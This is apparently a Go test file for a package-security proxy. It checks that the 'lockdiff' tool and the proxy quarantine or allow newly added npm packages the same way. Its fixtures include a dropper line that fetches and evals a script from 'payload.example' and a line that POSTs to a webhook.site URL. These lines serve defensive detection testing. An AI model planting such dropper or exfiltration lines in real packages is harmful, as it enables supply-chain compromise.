package lockdiff

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/osv"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/proxy"
	"github.com/akhilkinnera01/douse/internal/store"
)

// TestLockdiffAndProxyChooseSameBaselineForAddedPackages verifies end-to-end
// baseline and verdict parity between `douse lockdiff` and `douse run` (proxy)
// for packages new to a project (#165 and #184).
func TestLockdiffAndProxyChooseSameBaselineForAddedPackages(t *testing.T) {
	now := time.Now().UTC()

	type relSpec struct {
		tgz         []byte
		sri         string
		publishedAt time.Time
		unavailable bool
	}

	envNetCode := `const https = require("https"); exports.get = () => https.get(process.env.API_URL);` + "\n"
	cleanCode := `module.exports = (x) => x + 1;` + "\n"
	netOnlyCode := `const https = require("https"); exports.get = (u) => https.get(u);` + "\n"
	dropperCode := `fetch("https://payload.example/stage2.js").then((r) => r.text()).then((src) => eval(src));` + "\n"
	suspiciousCode := `fetch("https://webhook.site/abc-123", { method: "POST", body: "hi" });` + "\n"
	esutilsObf := `var re = /[\xAA\xB5\xBA\xC0-\xD6\xD8-\xF6\xF8-\u02C1\u02C6-\u02D1\u02E0-\u02E4\u02EC\u02EE\u0370-\u0374\u0376\u0377\u037A-\u037D\u037F\u0386\u0388-\u038A\u038C\u038E-\u03A1\u03A3-\u03F5\u03F7-\u0481]/; exports.ok = re;` + "\n"
	esutilsV2 := esutilsObf + `function fromCodePoint(cp) { if (cp <= 0xFFFF) { return String.fromCharCode(cp); } var cu1 = String.fromCharCode(Math.floor((cp - 0x10000) / 0x400) + 0xD800); var cu2 = String.fromCharCode(((cp - 0x10000) % 0x400) + 0xDC00); return cu1 + cu2; } exports.fromCodePoint = fromCodePoint;` + "\n"
	mcpAjv := `exports.compile = (src) => new Function("data", src);` + "\n"
	mcpBase64 := `function encodeBase64(bytes) {
  let binary = "";
  const chunk = 32768;
  for (let offset = 0; offset < bytes.length; offset += chunk) binary += String.fromCodePoint(...bytes.subarray(offset, offset + chunk));
  return btoa(binary);
}
exports.encodeBase64 = encodeBase64;
`
	elf1 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("A"), 64)...)
	elf2 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("B"), 64)...)

	cleanOSVSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"vulns":[]}`))
	}))
	defer cleanOSVSrv.Close()

	mkJS := func(pkg, ver string, files map[string]string, pub time.Time) relSpec {
		tgz, sri := makeTarball(t, pkg, ver, files, nil)
		return relSpec{tgz: tgz, sri: sri, publishedAt: pub}
	}
	mkBin := func(pkg, ver, binPath string, elf []byte, pub time.Time) relSpec {
		tgz, sri := makePlatformBinaryTarball(t, pkg, ver, binPath, elf)
		return relSpec{tgz: tgz, sri: sri, publishedAt: pub}
	}

	base2x := now.Add(-365 * 24 * time.Hour)

	cases := []struct {
		name         string
		pkg          string
		target       string
		profile      policy.Profile
		withOSV      bool
		releases     map[string]relSpec
		wantPrev     string
		wantDecision model.DecisionKind
		wantUnverif  bool
	}{
		{
			name:    "esutils_aged_close_predecessors_fast_lane",
			pkg:     "esutils-parity",
			target:  "2.0.3",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"1.1.6": mkJS("esutils-parity", "1.1.6", map[string]string{"lib/code.js": esutilsObf}, base2x.Add(-120*24*time.Hour)),
				"2.0.0": mkJS("esutils-parity", "2.0.0", map[string]string{"lib/code.js": esutilsV2 + "// 2.0.0\n"}, base2x),
				"2.0.1": mkJS("esutils-parity", "2.0.1", map[string]string{"lib/code.js": esutilsV2 + "// 2.0.1\n"}, base2x.Add(46*time.Hour)),
				"2.0.2": mkJS("esutils-parity", "2.0.2", map[string]string{"lib/code.js": esutilsV2 + "// 2.0.2\n"}, base2x.Add(46*time.Hour+11*time.Minute)),
				"2.0.3": mkJS("esutils-parity", "2.0.3", map[string]string{"lib/code.js": esutilsV2 + "// 2.0.3\n"}, now.Add(-30*24*time.Hour)),
			},
			wantPrev:     "2.0.2",
			wantDecision: model.DecisionAllowFastLane,
		},
		{
			name:    "mcp_server_encodeBase64_fast_lane",
			pkg:     "mcp-server-parity",
			target:  "2.5.0",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"2.3.1": mkJS("mcp-server-parity", "2.3.1", map[string]string{"dist/ajv.js": mcpAjv}, now.Add(-71*24*time.Hour)),
				"2.4.0": mkJS("mcp-server-parity", "2.4.0", map[string]string{"dist/ajv.js": mcpAjv, "dist/ext.js": mcpBase64}, now.Add(-53*24*time.Hour)),
				"2.5.0": mkJS("mcp-server-parity", "2.5.0", map[string]string{"dist/ajv.js": mcpAjv, "dist/ext.js": mcpBase64 + "// patch\n"}, now.Add(-7*24*time.Hour)),
			},
			wantPrev:     "2.4.0",
			wantDecision: model.DecisionAllowFastLane,
		},
		{
			name:    "sleeper_env_net_quarantines_both",
			pkg:     "sleeper-env-net",
			target:  "1.0.2",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"1.0.0": mkJS("sleeper-env-net", "1.0.0", map[string]string{"index.js": cleanCode}, now.Add(-30*24*time.Hour)),
				"1.0.1": mkJS("sleeper-env-net", "1.0.1", map[string]string{"index.js": envNetCode + "// 1\n"}, now.Add(-10*24*time.Hour)),
				"1.0.2": mkJS("sleeper-env-net", "1.0.2", map[string]string{"index.js": envNetCode + "// 2\n"}, now.Add(-1*time.Hour)),
			},
			wantPrev:     "1.0.0",
			wantDecision: model.DecisionQuarantine,
		},
		{
			name:    "sleeper_aged_rapid_burst_quarantines_both",
			pkg:     "sleeper-burst-parity",
			target:  "1.0.3",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"1.0.0": mkJS("sleeper-burst-parity", "1.0.0", map[string]string{"index.js": cleanCode}, now.Add(-60*24*time.Hour)),
				"1.0.1": mkJS("sleeper-burst-parity", "1.0.1", map[string]string{"index.js": envNetCode + "// 1\n"}, now.Add(-30*24*time.Hour)),
				"1.0.2": mkJS("sleeper-burst-parity", "1.0.2", map[string]string{"index.js": envNetCode + "// 2\n"}, now.Add(-30*24*time.Hour+time.Hour)),
				"1.0.3": mkJS("sleeper-burst-parity", "1.0.3", map[string]string{"index.js": envNetCode + "// 3\n"}, now.Add(-1*time.Hour)),
			},
			wantPrev:     "1.0.0",
			wantDecision: model.DecisionQuarantine,
		},
		{
			name:    "sleeper_aged_dropper_quarantines_both",
			pkg:     "sleeper-dropper",
			target:  "1.0.1",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"0.9.0": mkJS("sleeper-dropper", "0.9.0", map[string]string{"index.js": cleanCode}, now.Add(-60*24*time.Hour)),
				"1.0.0": mkJS("sleeper-dropper", "1.0.0", map[string]string{"index.js": dropperCode + "// 1\n"}, now.Add(-10*24*time.Hour)),
				"1.0.1": mkJS("sleeper-dropper", "1.0.1", map[string]string{"index.js": dropperCode + "// 2\n"}, now.Add(-1*time.Hour)),
			},
			wantPrev:     "0.9.0",
			wantDecision: model.DecisionQuarantine,
		},
		{
			name:    "sleeper_sameelf3_native_binary_quarantines_both",
			pkg:     "sameelf3-parity",
			target:  "1.0.3",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"0.9.0": mkJS("sameelf3-parity", "0.9.0", map[string]string{"index.js": cleanCode}, now.Add(-90*24*time.Hour)),
				"1.0.0": mkJS("sameelf3-parity", "1.0.0", map[string]string{"index.js": cleanCode, "bin/helper": string(elf1)}, now.Add(-40*24*time.Hour)),
				"1.0.1": mkJS("sameelf3-parity", "1.0.1", map[string]string{"index.js": cleanCode, "bin/helper": string(elf1)}, now.Add(-25*24*time.Hour)),
				"1.0.2": mkJS("sameelf3-parity", "1.0.2", map[string]string{"index.js": cleanCode, "bin/helper": string(elf1)}, now.Add(-10*24*time.Hour)),
				"1.0.3": mkJS("sameelf3-parity", "1.0.3", map[string]string{"index.js": cleanCode, "bin/helper": string(elf1)}, now.Add(-1*time.Hour)),
			},
			wantPrev:     "0.9.0",
			wantDecision: model.DecisionQuarantine,
		},
		{
			name:    "rapid_fire_triple_publish_quarantines_both",
			pkg:     "burst-parity",
			target:  "1.0.3",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"1.0.0": mkJS("burst-parity", "1.0.0", map[string]string{"index.js": cleanCode}, now.Add(-10*24*time.Hour)),
				"1.0.1": mkJS("burst-parity", "1.0.1", map[string]string{"index.js": envNetCode + "// 1\n"}, now.Add(-3*time.Minute)),
				"1.0.2": mkJS("burst-parity", "1.0.2", map[string]string{"index.js": envNetCode + "// 2\n"}, now.Add(-2*time.Minute)),
				"1.0.3": mkJS("burst-parity", "1.0.3", map[string]string{"index.js": envNetCode + "// 3\n"}, now.Add(-1*time.Minute)),
			},
			wantPrev:     "1.0.0",
			wantDecision: model.DecisionQuarantine,
		},
		{
			name:    "suspicious_egress_aged_predecessor_rejected_by_both",
			pkg:     "webhook-parity",
			target:  "1.0.2",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"1.0.0": mkJS("webhook-parity", "1.0.0", map[string]string{"index.js": cleanCode}, now.Add(-30*24*time.Hour)),
				"1.0.1": mkJS("webhook-parity", "1.0.1", map[string]string{"index.js": suspiciousCode + "// 1\n"}, now.Add(-10*24*time.Hour)),
				"1.0.2": mkJS("webhook-parity", "1.0.2", map[string]string{"index.js": suspiciousCode + "// 2\n"}, now.Add(-1*time.Hour)),
			},
			wantPrev:     "1.0.0",
			wantDecision: model.DecisionQuarantine,
		},
		{
			name:    "unverified_history_missing_anchor_matches_both",
			pkg:     "unverified-parity",
			target:  "1.0.2",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"1.0.0": {publishedAt: now.Add(-30 * 24 * time.Hour), unavailable: true},
				"1.0.1": mkJS("unverified-parity", "1.0.1", map[string]string{"index.js": cleanCode}, now.Add(-3*time.Hour)),
				"1.0.2": mkJS("unverified-parity", "1.0.2", map[string]string{"index.js": netOnlyCode}, now.Add(-1*time.Hour)),
			},
			wantPrev:     "",
			wantDecision: model.DecisionAllowWarn,
			wantUnverif:  true,
		},
		{
			name:    "genesis_platform_binary_with_osv_allows_both",
			pkg:     "genesis-bin-osv",
			target:  "7.0.2",
			profile: policy.ProfileBalanced,
			withOSV: true,
			releases: map[string]relSpec{
				"7.0.1-rc": mkBin("genesis-bin-osv", "7.0.1-rc", "bin/tool", elf1, now.Add(-120*24*time.Hour)),
				"7.0.2":    mkBin("genesis-bin-osv", "7.0.2", "bin/tool", elf2, now.Add(-90*24*time.Hour)),
			},
			wantPrev:     "7.0.1-rc",
			wantDecision: model.DecisionAllowFastLane,
		},
		{
			name:    "genesis_platform_binary_without_osv_quarantines_both",
			pkg:     "genesis-bin-noosv",
			target:  "7.0.2",
			profile: policy.ProfileBalanced,
			withOSV: false,
			releases: map[string]relSpec{
				"7.0.1-rc": mkBin("genesis-bin-noosv", "7.0.1-rc", "bin/tool", elf1, now.Add(-120*24*time.Hour)),
				"7.0.2":    mkBin("genesis-bin-noosv", "7.0.2", "bin/tool", elf2, now.Add(-90*24*time.Hour)),
			},
			wantPrev:     "",
			wantDecision: model.DecisionQuarantine,
			wantUnverif:  true,
		},
		{
			name:    "verified_young_predecessor_matches_both",
			pkg:     "young-clean-parity",
			target:  "1.0.2",
			profile: policy.ProfileBalanced,
			releases: map[string]relSpec{
				"1.0.0": mkJS("young-clean-parity", "1.0.0", map[string]string{"index.js": netOnlyCode + "// 0\n"}, now.Add(-30*24*time.Hour)),
				"1.0.1": mkJS("young-clean-parity", "1.0.1", map[string]string{"index.js": netOnlyCode + "// 1\n"}, now.Add(-2*time.Hour)),
				"1.0.2": mkJS("young-clean-parity", "1.0.2", map[string]string{"index.js": netOnlyCode + "// 2\n"}, now.Add(-1*time.Hour)),
			},
			wantPrev:     "1.0.1",
			wantDecision: model.DecisionAllowFastLane,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var reg *httptest.Server
			reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == "/"+tc.pkg {
					times := make(map[string]string, len(tc.releases))
					versions := make(map[string]any, len(tc.releases))
					for ver, rel := range tc.releases {
						times[ver] = rel.publishedAt.Format(time.RFC3339)
						dist := map[string]string{
							"tarball": reg.URL + "/" + tc.pkg + "/-/" + tc.pkg + "-" + ver + ".tgz",
						}
						if rel.sri != "" {
							dist["integrity"] = rel.sri
						}
						versions[ver] = map[string]any{
							"name":    tc.pkg,
							"version": ver,
							"dist":    dist,
						}
					}
					w.Header().Set("Content-Type", "application/json")
					_ = json.NewEncoder(w).Encode(map[string]any{
						"name":      tc.pkg,
						"dist-tags": map[string]string{"latest": tc.target},
						"time":      times,
						"versions":  versions,
					})
					return
				}
				for ver, rel := range tc.releases {
					if r.URL.Path == "/"+tc.pkg+"/-/"+tc.pkg+"-"+ver+".tgz" {
						if rel.unavailable {
							http.NotFound(w, r)
							return
						}
						_, _ = w.Write(rel.tgz)
						return
					}
				}
				http.NotFound(w, r)
			}))
			defer reg.Close()

			var osvClient *osv.Client
			if tc.withOSV {
				osvClient = osv.NewClient(osv.Options{BaseURL: cleanOSVSrv.URL, Timeout: 2 * time.Second})
			}

			// 1. Run lockdiff on ChangeAdded (empty base -> head containing tc.target).
			targetRel := tc.releases[tc.target]
			head := Lockfile{
				LockfileVersion: 3,
				Entries: []Entry{{
					Package:   tc.pkg,
					Version:   tc.target,
					Resolved:  reg.URL + "/" + tc.pkg + "/-/" + tc.pkg + "-" + tc.target + ".tgz",
					Integrity: targetRel.sri,
					SHA512:    ParseIntegritySHA512(targetRel.sri),
				}},
			}
			rep, err := Evaluate(context.Background(), Lockfile{LockfileVersion: 3}, head, Options{
				RegistryURL:  reg.URL,
				AllowPrivate: true,
				Profile:      tc.profile,
				OSVClient:    osvClient,
			})
			if err != nil {
				t.Fatalf("lockdiff Evaluate: %v", err)
			}
			if len(rep.Items) != 1 {
				t.Fatalf("lockdiff items = %d, want 1", len(rep.Items))
			}
			ldItem := rep.Items[0]

			// 2. Run real proxy on a cold empty store for the exact same tarball.
			st, err := store.New(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			polOpts, err := policy.OptionsForProfile(tc.profile)
			if err != nil {
				t.Fatal(err)
			}
			polOpts.OSVClient = osvClient
			srv, err := proxy.NewServer(proxy.Config{
				UpstreamURL:          reg.URL,
				Store:                st,
				Engine:               policy.NewEngine(polOpts),
				OSVClient:            osvClient,
				FailMode:             proxy.FailClosed,
				AllowPrivateUpstream: true,
			})
			if err != nil {
				t.Fatal(err)
			}
			ts := httptest.NewServer(srv)
			defer ts.Close()

			resp, err := http.Get(ts.URL + "/" + tc.pkg + "/-/" + tc.pkg + "-" + tc.target + ".tgz")
			if err != nil {
				t.Fatal(err)
			}
			resp.Body.Close()
			events, err := st.QueryAudit(1)
			if err != nil || len(events) != 1 {
				t.Fatalf("proxy audit: %v (%d events)", err, len(events))
			}
			pxEv := events[0]

			// 3. Assert exact parity between lockdiff and proxy, and match expected verdict.
			if ldItem.Change.PrevVersion != pxEv.PrevVersion {
				t.Fatalf("baseline divergence: lockdiff prev=%q (%s) vs proxy prev=%q (%s)",
					ldItem.Change.PrevVersion, ldItem.BaselineSource, pxEv.PrevVersion, pxEv.BaselineSource)
			}
			if ldItem.Decision != pxEv.Decision {
				t.Fatalf("decision divergence: lockdiff=%s (%s) vs proxy=%s (%s)",
					ldItem.Decision, ldItem.Reason, pxEv.Decision, pxEv.Reason)
			}
			if ldItem.Change.PrevVersion != tc.wantPrev {
				t.Fatalf("prev version = %q, want %q", ldItem.Change.PrevVersion, tc.wantPrev)
			}
			if ldItem.Decision != tc.wantDecision {
				t.Fatalf("decision = %s (%s), want %s", ldItem.Decision, ldItem.Reason, tc.wantDecision)
			}
			if tc.wantUnverif {
				if ldItem.BaselineSource != proxy.BaselineUnverified || pxEv.BaselineSource != proxy.BaselineUnverified {
					t.Fatalf("baseline source: lockdiff=%q proxy=%q, want %q",
						ldItem.BaselineSource, pxEv.BaselineSource, proxy.BaselineUnverified)
				}
			}
		})
	}
}
